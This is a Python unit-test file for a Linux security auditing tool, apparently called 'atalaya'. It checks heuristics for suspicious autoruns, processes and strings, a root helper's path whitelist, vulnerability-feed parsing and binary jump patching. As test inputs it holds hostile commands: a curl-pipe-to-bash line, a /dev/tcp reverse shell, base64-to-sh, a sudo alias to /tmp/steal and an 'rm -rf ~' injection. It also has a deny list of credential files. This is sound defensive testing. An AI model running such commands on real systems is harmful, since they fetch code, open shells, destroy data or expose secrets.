"""Pruebas de la lógica pura (sin Qt, salvo parse_ports)."""

import json
import os
import stat
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from atalaya.services import audit, autoruns, control, describe, gpu, network, ports, processes, strings, syntax, trust, versions, virustotal, vulns
from atalaya.services.findings import Flag, Severity


class CommandHeuristics(unittest.TestCase):
    def sev(self, cmd):
        return max((f.severity for f in autoruns.command_flags(cmd)), default=Severity.INFO)

    def test_curl_pipe_sh(self):
        self.assertEqual(self.sev("curl -s http://x.y/a | bash"), Severity.HIGH)

    def test_reverse_shell(self):
        self.assertEqual(self.sev("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"), Severity.HIGH)

    def test_base64(self):
        self.assertEqual(self.sev("echo aGk= | base64 -d | sh"), Severity.HIGH)

    def test_tmp_executable(self):
        self.assertEqual(self.sev("/tmp/.x/payload --daemon"), Severity.HIGH)

    def test_normal_command(self):
        self.assertLess(self.sev("/usr/bin/true"), Severity.MEDIUM)

    def test_command_executable(self):
        self.assertEqual(autoruns.command_executable("-/usr/bin/foo --bar"), "/usr/bin/foo")
        self.assertEqual(autoruns.command_executable("FOO=1 /opt/x/y a"), "/opt/x/y")

    def test_shell_alias_sudo(self):
        flags = autoruns.shell_line_flags("alias sudo='/tmp/steal'")
        self.assertTrue(any(f.severity == Severity.HIGH for f in flags))
        self.assertEqual(autoruns.shell_line_flags("# alias sudo=x"), [])


class Crontab(unittest.TestCase):
    def test_user_and_system(self):
        user = "SHELL=/bin/sh\n# c\n*/5 * * * * /usr/bin/a --x\n@reboot /b\n"
        self.assertEqual(autoruns.parse_crontab(user, False), ["/usr/bin/a --x", "/b"])
        system = "17 * * * * root cd / && run-parts /etc/cron.hourly\n"
        self.assertEqual(autoruns.parse_crontab(system, True), ["cd / && run-parts /etc/cron.hourly"])

    def test_desktop(self):
        de = autoruns.parse_desktop("[Desktop Entry]\nName=X\nExec=x %U\nHidden=true\n[Action a]\nName=Y")
        self.assertEqual(de["Name"], "X")
        self.assertEqual(de["Hidden"], "true")


class ProcessHeuristics(unittest.TestCase):
    def test_deleted_and_memfd(self):
        f = processes.assess("x", "/usr/bin/x (deleted)", ["x"], {}, 1000, False)
        self.assertTrue(any(x.severity == Severity.HIGH for x in f))
        f = processes.assess("x", "/memfd:abc (deleted)", ["x"], {}, 1000, False)
        self.assertTrue(any("memoria" in x.reason for x in f))

    def test_fake_kernel_thread(self):
        f = processes.assess("[kworker/0:1]", "/tmp/k", ["[kworker/0:1]"], {}, 0, False)
        self.assertEqual(max(x.severity for x in f), Severity.HIGH)

    def test_ld_preload(self):
        f = processes.assess("x", "", ["x"], {"LD_PRELOAD": "/tmp/a.so"}, 1000, False)
        self.assertTrue(any("LD_PRELOAD" in x.reason for x in f))

    def test_kernel_thread_clean(self):
        self.assertEqual(processes.assess("kworker", "", [], None, 0, True), [])


class Strings(unittest.TestCase):
    def test_ascii_and_wide(self):
        data = b"\x00\x01hello world\x01\x01" + "wide string".encode("utf-16-le") + b"\x00\x00"
        found = {s.text for s in strings.extract(data, 5)}
        self.assertIn("hello world", found)
        self.assertIn("wide string", found)

    def test_tags(self):
        self.assertEqual(strings.classify("http://evil.example/x"), "URL")
        self.assertEqual(strings.classify("connect 10.0.0.1"), "IP")
        self.assertEqual(strings.classify("bash -i >& /dev/tcp/x"), "Shell")
        self.assertEqual(strings.classify("hola"), "")


class VirusTotal(unittest.TestCase):
    def test_parse_report(self):
        payload = {"data": {"attributes": {
            "last_analysis_stats": {"malicious": 5, "suspicious": 1, "harmless": 0, "undetected": 60},
            "last_analysis_results": {"A": {"category": "malicious", "result": "Trojan.X"},
                                      "B": {"category": "undetected", "result": None}},
            "names": ["a.out"],
            "popular_threat_classification": {"suggested_threat_label": "trojan.x"}}}}
        r = virustotal.parse_report("0" * 64, payload)
        self.assertEqual((r.malicious, r.total, r.label), (5, 66, "trojan.x"))
        self.assertEqual(r.detections, [("A", "Trojan.X")])

    def test_invalid_hash(self):
        with self.assertRaises(virustotal.VTError):
            virustotal.lookup("nohash", key="k")

    def test_key_file_is_private(self):
        with tempfile.TemporaryDirectory() as d, mock.patch.dict(os.environ, {"XDG_CONFIG_HOME": d}):
            virustotal.save_key("abc")
            mode = stat.S_IMODE(virustotal.key_path().stat().st_mode)
            self.assertEqual(mode, 0o600)
            os.environ.pop("VT_API_KEY", None)
            self.assertEqual(virustotal.load_key(), "abc")

    def test_sha256(self):
        with tempfile.NamedTemporaryFile() as f:
            f.write(b"abc")
            f.flush()
            self.assertEqual(virustotal.sha256_file(f.name),
                             "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")


class Trust(unittest.TestCase):
    def test_high_never_hidden(self):
        with mock.patch.object(trust, "is_trusted", return_value=True):
            self.assertFalse(trust.hideable(True, "k", [Flag(Severity.HIGH, "x")]))
            self.assertTrue(trust.hideable(False, "k", [Flag(Severity.LOW, "x")]))

    def test_user_list_roundtrip(self):
        with tempfile.TemporaryDirectory() as d, mock.patch.dict(os.environ, {"XDG_CONFIG_HOME": d}):
            trust._trusted = None
            trust.set_trusted("a", True)
            trust._trusted = None  # forzar relectura del disco
            self.assertTrue(trust.is_trusted("a"))
            trust.set_trusted("a", False)
            self.assertFalse(trust.is_trusted("a"))
            trust._trusted = None


class Describe(unittest.TestCase):
    def test_known(self):
        self.assertIn("red", describe.known("NetworkManager.service"))
        self.assertIn("kernel", describe.known("kworker/3:1-events"))
        self.assertEqual(describe.known("algo-desconocido"), "")

    def test_interpreter_not_described(self):
        self.assertEqual(describe.one_line("mi-hook", "/usr/bin/bash"), "")


class Network(unittest.TestCase):
    def test_public(self):
        self.assertTrue(network.is_public("8.8.8.8"))
        self.assertFalse(network.is_public("192.168.1.10"))

    def test_script_runners_never_known_legit(self):
        for exe in ("/usr/bin/bash", "/usr/bin/python3.13", "/usr/bin/nc", "/usr/bin/perl5.40",
                    "/usr/bin/socat (deleted)"):
            self.assertTrue(network.runs_scripts(exe), exe)
        for exe in ("/usr/lib/firefox/firefox", "/usr/bin/curl", "/usr/lib/systemd/systemd-resolved", ""):
            self.assertFalse(network.runs_scripts(exe), exe)

    def test_parse_ports(self):
        from atalaya.ui.network_page import parse_ports
        self.assertEqual(parse_ports("22, 80"), {22, 80})
        self.assertEqual(parse_ports(":443"), {443})
        self.assertEqual(parse_ports("8000-8002"), {8000, 8001, 8002})
        self.assertIsNone(parse_ports(""))
        self.assertIsNone(parse_ports("abc"))
        self.assertIsNone(parse_ports("70000"))


class TestPorts(unittest.TestCase):
    def test_lookup(self):
        self.assertEqual(ports.lookup(5355)[0], "LLMNR")
        self.assertEqual(ports.lookup(1716, "tcp6")[0], "KDE Connect")
        self.assertEqual(ports.lookup(4662, "tcp")[0], "eMule / aMule")
        self.assertEqual(ports.lookup(4672, "udp")[0], "eMule / aMule")
        self.assertEqual(ports.lookup(4672)[0], "eMule / aMule")
        self.assertIsNone(ports.lookup(47123))

    def test_hint(self):
        self.assertTrue(ports.hint(22).startswith("Suele ser SSH"))
        self.assertEqual(ports.hint(47123), "")



class PatchBytes(unittest.TestCase):
    def test_invert_short_and_near(self):
        from atalaya.services import patch
        self.assertEqual(patch.invert(bytes.fromhex("7428")), bytes.fromhex("7528"))
        self.assertEqual(patch.invert(bytes.fromhex("0f8512000000")), bytes.fromhex("0f8412000000"))

    def test_always_keeps_target(self):
        from atalaya.services import patch
        self.assertEqual(patch.always(bytes.fromhex("7428")), bytes.fromhex("eb28"))
        # 0f 84 rel32 (6 bytes) → e9 rel32+1 (5 bytes) + nop: mismo destino
        self.assertEqual(patch.always(bytes.fromhex("0f8412000000")), bytes.fromhex("e91300000090"))

    def test_never_and_bad_input(self):
        from atalaya.services import patch
        self.assertEqual(patch.never(bytes.fromhex("7428")), b"\x90\x90")
        with self.assertRaises(patch.PatchError):
            patch.invert(b"\x90")
        with self.assertRaises(patch.PatchError):
            patch.parse_hex("9")

    def test_session_never_touches_original(self):
        from atalaya.services import patch
        with tempfile.TemporaryDirectory() as d, mock.patch.object(patch, "cache_dir", lambda: Path(d) / "c"):
            orig = Path(d) / "prog"
            orig.write_bytes(b"\x00" * 4 + b"\x74\x28" + b"\x00" * 4)
            s = patch.Session(orig)
            s.add(0x1004, 4, b"\x74\x28", b"\x75\x28", "invertir")
            with self.assertRaises(patch.PatchError):
                s.add(0x1004, 4, b"\x74\x28", b"\x90", "corto")
            s.save_as(Path(d) / "copia")
            self.assertEqual((Path(d) / "copia").read_bytes()[4:6], b"\x75\x28")
            self.assertEqual(orig.read_bytes()[4:6], b"\x74\x28")
            with self.assertRaises(patch.PatchError):
                s.save_as(orig)
            s.add(0x1004, 4, b"\x75\x28", b"\x74\x28", "volver")  # vuelve al original
            self.assertEqual(s.patches, [])


class FlowGraph(unittest.TestCase):
    SAMPLE = """
    1000:\t31 c0                \txor    eax,eax
    1002:\t83 ff 05             \tcmp    edi,0x5
    1005:\t74 05                \tje     100c <f+0xc>
    1007:\t83 c0 01             \tadd    eax,0x1
    100a:\teb f6                \tjmp    1002 <f+0x2>
    100c:\tc3                   \tret
    100d:\t90                   \tnop
"""

    def test_blocks_edges_and_loop(self):
        from atalaya.services import cfg
        g = cfg.build(cfg.parse_objdump(self.SAMPLE), 0x1000)
        self.assertEqual(sorted(g.blocks), [0x1000, 0x1002, 0x1007, 0x100c])
        kinds = {(e.src, e.dst): e.kind for e in g.edges}
        self.assertEqual(kinds[(0x1002, 0x100c)], "true")
        self.assertEqual(kinds[(0x1002, 0x1007)], "false")
        self.assertEqual(g.loops, 1)
        self.assertTrue(next(e for e in g.edges if e.src == 0x1007).back)
        self.assertNotIn(0x100d, g.blocks)   # lo que sigue al ret no es de la función

    def test_layout_without_graphviz(self):
        from atalaya.services import cfg
        g = cfg.build(cfg.parse_objdump(self.SAMPLE), 0x1000)
        cfg._layout_layers(g, {a: (100.0, 40.0) for a in g.blocks})
        self.assertLess(g.blocks[0x1000].y, g.blocks[0x1002].y)


class CveDetails(unittest.TestCase):
    def test_arch_json(self):
        info = vulns.parse_arch_cve({"name": "CVE-2025-6020", "type": "arbitrary filesystem access",
                                     "vector": "Local", "description": "Bad\r\nthing",
                                     "references": ["https://x.org/a", "http://inseguro"]})
        self.assertEqual(info.kind, "acceder a ficheros que no debería")
        self.assertTrue(info.vector.startswith("local"))
        self.assertEqual(info.description, "Bad\nthing")
        self.assertEqual(info.references, ["https://x.org/a"])

    def test_nvd_json(self):
        data = {"vulnerabilities": [{"cve": {"id": "CVE-2024-1", "descriptions": [
            {"lang": "es", "value": "x"}, {"lang": "en", "value": "Overflow"}],
            "metrics": {"cvssMetricV31": [{"cvssData": {"attackVector": "NETWORK"}}]},
            "references": [{"url": "https://a.b/c"}]}}]}
        info = vulns.parse_nvd_cve(data)
        self.assertEqual((info.name, info.description), ("CVE-2024-1", "Overflow"))
        self.assertTrue(info.vector.startswith("remoto"))

    def test_rejects_non_cve(self):
        with self.assertRaises(ValueError):
            vulns.cve_details("../../etc", True)

if __name__ == "__main__":
    unittest.main()


class Helper(unittest.TestCase):
    """El ayudante corre como root: su lista blanca es lo que impide filtrar secretos."""

    def setUp(self):
        from atalaya import helper
        self.h = helper

    def test_allowed(self):
        self.assertEqual(self.h.allowed("/etc/sudoers"), os.path.realpath("/etc/sudoers"))
        self.h.allowed("/var/spool/cron/root")

    def test_denied(self):
        for bad in ("/etc/shadow", "/etc/sudoers.d/../shadow", "/root/.ssh/id_rsa",
                    "/root/.ssh/id_ed25519.pub", "/etc/NetworkManager/system-connections/x",
                    "relative/path", "/etc/sudoers\0x", "/etc/sudoersX"):
            with self.subTest(bad=bad), self.assertRaises(PermissionError):
                self.h.allowed(bad)

    def test_symlink_escape(self):
        with tempfile.TemporaryDirectory() as d:
            link = os.path.join(d, "l")
            os.symlink("/etc/shadow", link)
            with mock.patch.object(self.h, "READ_PATHS", (d + "/",)), self.assertRaises(PermissionError):
                self.h.allowed(link)

    def test_unknown_op_rejected(self):
        import io
        out = io.StringIO()
        with mock.patch("sys.stdin", io.StringIO('{"id":1,"op":"exec","arg":"id"}\n{"id":2,"op":"ping"}\n')), \
                mock.patch("sys.stdout", out):
            self.h.main()
        lines = [json.loads(x) for x in out.getvalue().splitlines()]
        self.assertFalse(lines[0]["ok"])
        self.assertIn("no permitida", lines[0]["error"])
        self.assertTrue(lines[1]["ok"])


class Contrast(unittest.TestCase):
    """Que un cambio de color no deje texto ilegible (WCAG 2.2 AA: 4,5:1), en tema
    oscuro y claro. Los fondos son los de Breeze Dark y Breeze (Base y AlternateBase)."""

    DARK_BASES = ("#141618", "#1d1f22", "#202326")
    LIGHT_BASES = ("#ffffff", "#f7f7f7", "#eff0f1")

    def sets(self):
        from atalaya.ui import theme as t
        return ((t.SEVERITY_DARK, t.CODE_DARK, self.DARK_BASES, "#fcfcfc"),
                (t.SEVERITY_LIGHT, t.CODE_LIGHT, self.LIGHT_BASES, "#232629"))

    def test_severity_on_tinted_rows(self):
        from atalaya.ui import theme as t
        for sev_colors, _code, bases, text in self.sets():
            for sev, color in sev_colors.items():
                for row in bases:
                    tint = t.blend(color, row, (26 if sev == 1 else 40) / 255)
                    with self.subTest(sev=sev, row=row):
                        self.assertGreaterEqual(t.contrast(color, row), 4.5)
                        self.assertGreaterEqual(t.contrast(color, tint), 4.5)
                        self.assertGreaterEqual(t.contrast(text, tint), 4.5)

    def test_code_colors(self):
        from atalaya.ui import theme as t
        for _sev, code, bases, _text in self.sets():
            for name, color in code.items():
                for bg in bases:
                    with self.subTest(name=name, bg=bg):
                        self.assertGreaterEqual(t.contrast(color, bg), 4.5)

    def test_muted_text(self):
        from atalaya.ui import theme as t
        for _sev, _code, bases, text in self.sets():
            for bg in bases:
                with self.subTest(bg=bg):
                    self.assertGreaterEqual(t.contrast(t.muted_for(text, bg), bg), 4.5)


class Gpu(unittest.TestCase):
    def test_fdinfo_amd(self):
        text = "drm-driver:\tamdgpu\ndrm-client-id:\t56\ndrm-pdev:\t0000:05:00.0\n" \
               "drm-resident-vram:\t109676 KiB\ndrm-memory-vram:\t109676 KiB\n"
        self.assertEqual(gpu.parse_fdinfo(text), ("0000:05:00.0/56", 109676 * 1024))

    def test_fdinfo_without_vram(self):
        self.assertIsNone(gpu.parse_fdinfo("drm-driver:\tnvidia-drm\ndrm-client-id:\t3\n"))

    def test_nvidia_pids(self):
        text = """GPU 00000000:01:00.0
    Processes
        Process ID                        : 1490
            Type                          : C+G
            Used GPU Memory               : 14 MiB
        Process ID                        : 2000
            Type                          : G
            Used GPU Memory               : Not available in WDDM driver model
"""
        self.assertEqual(gpu.parse_nvidia_pids(text), {1490: 14 * 1024 * 1024})


class Control(unittest.TestCase):
    def test_scope(self):
        self.assertEqual(control.systemd_scope("systemd (sistema) · multi-user.target"), "system")
        self.assertEqual(control.systemd_scope("systemd (usuario) · default.target"), "user")
        self.assertEqual(control.systemd_scope("systemd (usuario, global) · default.target"), "global")
        self.assertIsNone(control.systemd_scope("cron"))

    def test_commands(self):
        self.assertEqual(control.systemd_command("foo.service", "system", "disable-now"),
                         ["systemctl", "disable", "--now", "--", "foo.service"])
        self.assertEqual(control.systemd_command("foo.service", "user", "stop"),
                         ["systemctl", "--user", "stop", "--", "foo.service"])
        self.assertEqual(control.systemd_command("foo.service", "global", "disable")[:3],
                         ["pkexec", "systemctl", "--global"])
        with self.assertRaises(ValueError):
            control.systemd_command("foo; rm -rf ~", "system", "stop")
        with self.assertRaises(ValueError):
            control.systemd_command("--now", "system", "stop")

    def test_xdg_user_file_toggles_hidden(self):
        with tempfile.TemporaryDirectory() as d:
            udir = Path(d) / "autostart"
            udir.mkdir()
            f = udir / "app.desktop"
            f.write_text("[Desktop Entry]\nName=App\nExec=app\n[Desktop Action x]\nExec=y\n")
            self.assertTrue(control.xdg_set_enabled(str(f), False, udir).ok)
            text = f.read_text()
            self.assertIn("Hidden=true", text)
            self.assertLess(text.index("Hidden=true"), text.index("[Desktop Action x]"))
            self.assertTrue(control.xdg_set_enabled(str(f), True, udir).ok)
            self.assertIn("Hidden=false", f.read_text())
            self.assertNotIn("Hidden=true", f.read_text())

    def test_xdg_system_file_gets_override(self):
        with tempfile.TemporaryDirectory() as d:
            sysdir, udir = Path(d) / "etc", Path(d) / "autostart"
            sysdir.mkdir()
            src = sysdir / "app.desktop"
            src.write_text("[Desktop Entry]\nName=App\nExec=app\n")
            self.assertTrue(control.xdg_set_enabled(str(src), False, udir).ok)
            override = udir / "app.desktop"
            self.assertIn("Hidden=true", override.read_text())
            self.assertEqual(src.read_text(), "[Desktop Entry]\nName=App\nExec=app\n")
            self.assertTrue(control.xdg_set_enabled(str(src), True, udir).ok)
            self.assertFalse(override.exists())

    def test_xdg_never_deletes_users_own_override(self):
        with tempfile.TemporaryDirectory() as d:
            sysdir, udir = Path(d) / "etc", Path(d) / "autostart"
            sysdir.mkdir()
            udir.mkdir()
            src = sysdir / "app.desktop"
            src.write_text("[Desktop Entry]\nExec=app\n")
            (udir / "app.desktop").write_text("[Desktop Entry]\nExec=mine\n")
            control.xdg_set_enabled(str(src), True, udir)
            self.assertTrue((udir / "app.desktop").exists())
            self.assertFalse(control.xdg_set_enabled(str(src), False, udir).ok)


class Versions(unittest.TestCase):
    """Casos comprobados contra `vercmp` (pacman) y `dpkg --compare-versions`."""

    def test_alpm(self):
        lt = [("1.0", "1.1"), ("1.9", "1.10"), ("1.0alpha", "1.0"), ("1.0", "1.0.a"),
              ("1.0-1", "1.0-2"), ("2.0-1", "1:0.1-1"), ("1.0rc1", "1.0")]
        for a, b in lt:
            with self.subTest(a=a, b=b):
                self.assertLess(versions.alpm_compare(a, b), 0)
                self.assertGreater(versions.alpm_compare(b, a), 0)
        self.assertEqual(versions.alpm_compare("1.0", "1.0-5"), 0)  # sin release: no cuenta

    def test_dpkg(self):
        lt = [("1.0~rc1", "1.0"), ("1.0", "1.0+b1"), ("1.9", "1.10"), ("2.0", "1:0.9"),
              ("1.5.2-6+deb12u2", "1.5.2-6+deb12u3"), ("1:1.2.13.dfsg-1", "1:1.2.13.dfsg-1+deb12u1"),
              ("3.0.11-1~deb12u2", "3.0.11-1")]
        for a, b in lt:
            with self.subTest(a=a, b=b):
                self.assertLess(versions.dpkg_compare(a, b), 0)
                self.assertGreater(versions.dpkg_compare(b, a), 0)
        self.assertEqual(versions.dpkg_compare("1.00", "1.0"), 0)


class Vulns(unittest.TestCase):
    def test_family(self):
        cases = {("arch", ""): "arch", ("endeavouros", "arch"): "arch", ("debian", ""): "debian",
                 ("ubuntu", "debian"): "ubuntu", ("linuxmint", "ubuntu debian"): "ubuntu",
                 ("kali", "debian"): "apt", ("fedora", ""): "fedora", ("rocky", "rhel centos fedora"): "fedora",
                 ("opensuse-leap", "suse opensuse"): "suse", ("void", ""): "void", ("nixos", ""): ""}
        for (i, like), fam in cases.items():
            with self.subTest(id=i):
                self.assertEqual(vulns.family({"ID": i, "ID_LIKE": like}), fam)

    def test_arch_match(self):
        avgs = [
            {"name": "AVG-1", "packages": ["openssl"], "status": "Fixed", "severity": "High",
             "type": "arbitrary code execution", "fixed": "3.0.2-1", "issues": ["CVE-2024-1"]},
            {"name": "AVG-2", "packages": ["openssl"], "status": "Fixed", "severity": "Low",
             "type": "denial of service", "fixed": "1.0-1", "issues": ["CVE-2010-1"]},
            {"name": "AVG-3", "packages": ["pam"], "status": "Vulnerable", "severity": "Medium",
             "type": "unknown", "fixed": None, "issues": ["CVE-2025-6020"]},
            {"name": "AVG-4", "packages": ["vim"], "status": "Not affected", "severity": "High",
             "type": "unknown", "fixed": None, "issues": []},
        ]
        got = vulns.arch_match(avgs, {"openssl": "3.0.1-1", "pam": "1.7-1", "vim": "9.1-1"})
        self.assertEqual([(v.package, v.advisory, v.fixed) for v in got],
                         [("openssl", "AVG-1", "3.0.2-1"), ("pam", "AVG-3", None)])
        self.assertEqual(got[0].kind, "ejecutar código")
        self.assertEqual(got[0].level, 2)

    def test_debian(self):
        data = {"zlib": {
            "CVE-2026-1": {"releases": {"bookworm": {"status": "resolved", "urgency": "not yet assigned",
                                                     "fixed_version": "1:1.2.13.dfsg-1+deb12u1"}}},
            "CVE-2026-2": {"releases": {"bookworm": {"status": "open", "urgency": "low", "nodsa": "Minor"}}},
            "CVE-2026-3": {"releases": {"bookworm": {"status": "open", "urgency": "unimportant"}}},
            "CVE-2026-4": {"releases": {"bookworm": {"status": "resolved", "fixed_version": "0"}}},
            "CVE-2026-5": {"releases": {"trixie": {"status": "open", "urgency": "high"}}}}}
        dist = vulns.debian_distill(data, "bookworm")
        self.assertEqual(sorted(r[0] for r in dist["zlib"]), ["CVE-2026-1", "CVE-2026-2"])
        got, eol = vulns.debian_match(dist, {"zlib": ("1:1.2.13.dfsg-1", ["zlib1g"])})
        fixed = [v for v in got if v.fixed]
        self.assertEqual(fixed[0].package, "zlib (zlib1g)")
        self.assertEqual(fixed[0].fixed, "1:1.2.13.dfsg-1+deb12u1")
        self.assertTrue([v for v in got if not v.fixed][0].minor)
        got, _ = vulns.debian_match(dist, {"zlib": ("1:1.2.13.dfsg-1+deb12u1", ["zlib1g"])})
        self.assertFalse([v for v in got if v.fixed])

    def test_apt(self):
        text = ("Listing...\n"
                "apt/focal-updates 2.0.11 amd64 [upgradable from: 2.0.10]\n"
                "gpgv/focal-updates,focal-security 2.2.19-3ubuntu2.5 amd64 [upgradable from: 2.2.19-3ubuntu2.4]\n"
                "libpam0g/oldstable-security 1.5.2-6+deb12u3 amd64 [upgradable from: 1.5.2-6+deb12u2]\n")
        got = vulns.apt_security(text)
        self.assertEqual([(v.package, v.installed, v.fixed) for v in got],
                         [("gpgv", "2.2.19-3ubuntu2.4", "2.2.19-3ubuntu2.5"),
                          ("libpam0g", "1.5.2-6+deb12u2", "1.5.2-6+deb12u3")])

    def test_dnf(self):
        dnf5 = json.dumps([{"name": "FEDORA-2026-6cdd6a8785", "type": "security", "severity": "Moderate",
                            "nevra": "libcurl-8.21.0-12.fc45.x86_64", "buildtime": 1},
                           {"name": "FEDORA-2026-x", "type": "bugfix", "severity": "None",
                            "nevra": "foo-1-1.fc45.noarch"}])
        got = vulns.dnf_parse(dnf5)
        self.assertEqual([(v.package, v.fixed, v.level, v.advisory) for v in got],
                         [("libcurl", "8.21.0-12.fc45", 1, "FEDORA-2026-6cdd6a8785")])
        dnf4 = "FEDORA-2024-abc Important/Sec. openssl-libs-1:3.1.4-3.fc39.x86_64\n"
        got = vulns.dnf_parse(dnf4)
        self.assertEqual((got[0].package, got[0].level), ("openssl-libs", 2))

    def test_zypper(self):
        xml = """<?xml version='1.0'?><stream>
<message type="warning">Repository 'x' metadata expired since 2026-07-10.</message>
<update-status version="0.6"><update-list>
<update kind="patch" name="openSUSE-Leap-16.0-1126" status="needed" category="recommended" severity="moderate"><summary>Recommended update for patterns-base</summary></update>
<update kind="patch" name="openSUSE-Leap-16.0-1004" status="needed" category="security" severity="important"><summary>Security update for ncurses</summary><issue-list><issue type="cve" id="CVE-2025-69720"/><issue type="bugzilla" id="1"/></issue-list></update>
</update-list></update-status></stream>"""
        got, expired = vulns.zypper_parse(xml)
        self.assertTrue(expired)
        self.assertEqual([(v.package, v.level, v.ids) for v in got], [("ncurses", 2, ["CVE-2025-69720"])])

    def test_findings_are_plain_language(self):
        rep = vulns.Report(source="x", upgrade_cmd="sudo pacman -Syu", vulns=[
            vulns.Vuln("openssl", "3.0.1-1", "3.0.2-1", 2, "ejecutar código", ["CVE-2024-1"], "AVG-1"),
            vulns.Vuln("pam", "1.7-1", None, 1, "", ["CVE-2025-6020"], "AVG-3")])
        f = audit.vuln_findings(rep)
        self.assertEqual(f[0].severity, Severity.MEDIUM)
        self.assertIn("sudo pacman -Syu", f[0].detail)
        self.assertIn("ejecutar código", f[0].detail)
        self.assertEqual(f[1].severity, Severity.INFO)
        self.assertIn("pam (media, de 2025)", f[1].detail)
        self.assertEqual(audit.vuln_findings(vulns.Report(error="x"))[0].severity, Severity.LOW)



@unittest.skipUnless(syntax.available(), "Pygments no está instalado")
class Syntax(unittest.TestCase):
    def test_shell_por_interprete(self):
        lang, lines = syntax.highlight('# hola\nif [ "$A" ]; then echo 1; fi\n', "x", "sh")
        self.assertIn("Bash", lang)
        self.assertEqual(lines[0], [(0, 6, "comment")])
        self.assertIn("keyword", {c for _s, _n, c in lines[1]})
        self.assertIn("variable", {c for _s, _n, c in lines[1]})

    def test_por_extension_y_lineas(self):
        text = "def f():\n    return 'a'\n"
        lang, lines = syntax.highlight(text, "x.py")
        self.assertEqual(lang, "Python")
        self.assertEqual(len(lines), text.count("\n") + 1)

    def test_columnas_en_utf16_como_qt(self):
        # Un emoji ocupa 2 unidades en UTF-16: la cadena que lo sigue empieza en la 4.
        _lang, lines = syntax.highlight("# 😀\necho 😀 'b'\n", "x.sh", "bash")
        self.assertEqual(lines[0], [(0, 4, "comment")])
        self.assertIn((8, 3, "string"), lines[1])

    def test_sin_lenguaje_conocido(self):
        self.assertIsNone(syntax.highlight("hola", "notas.sin_extension_rara"))
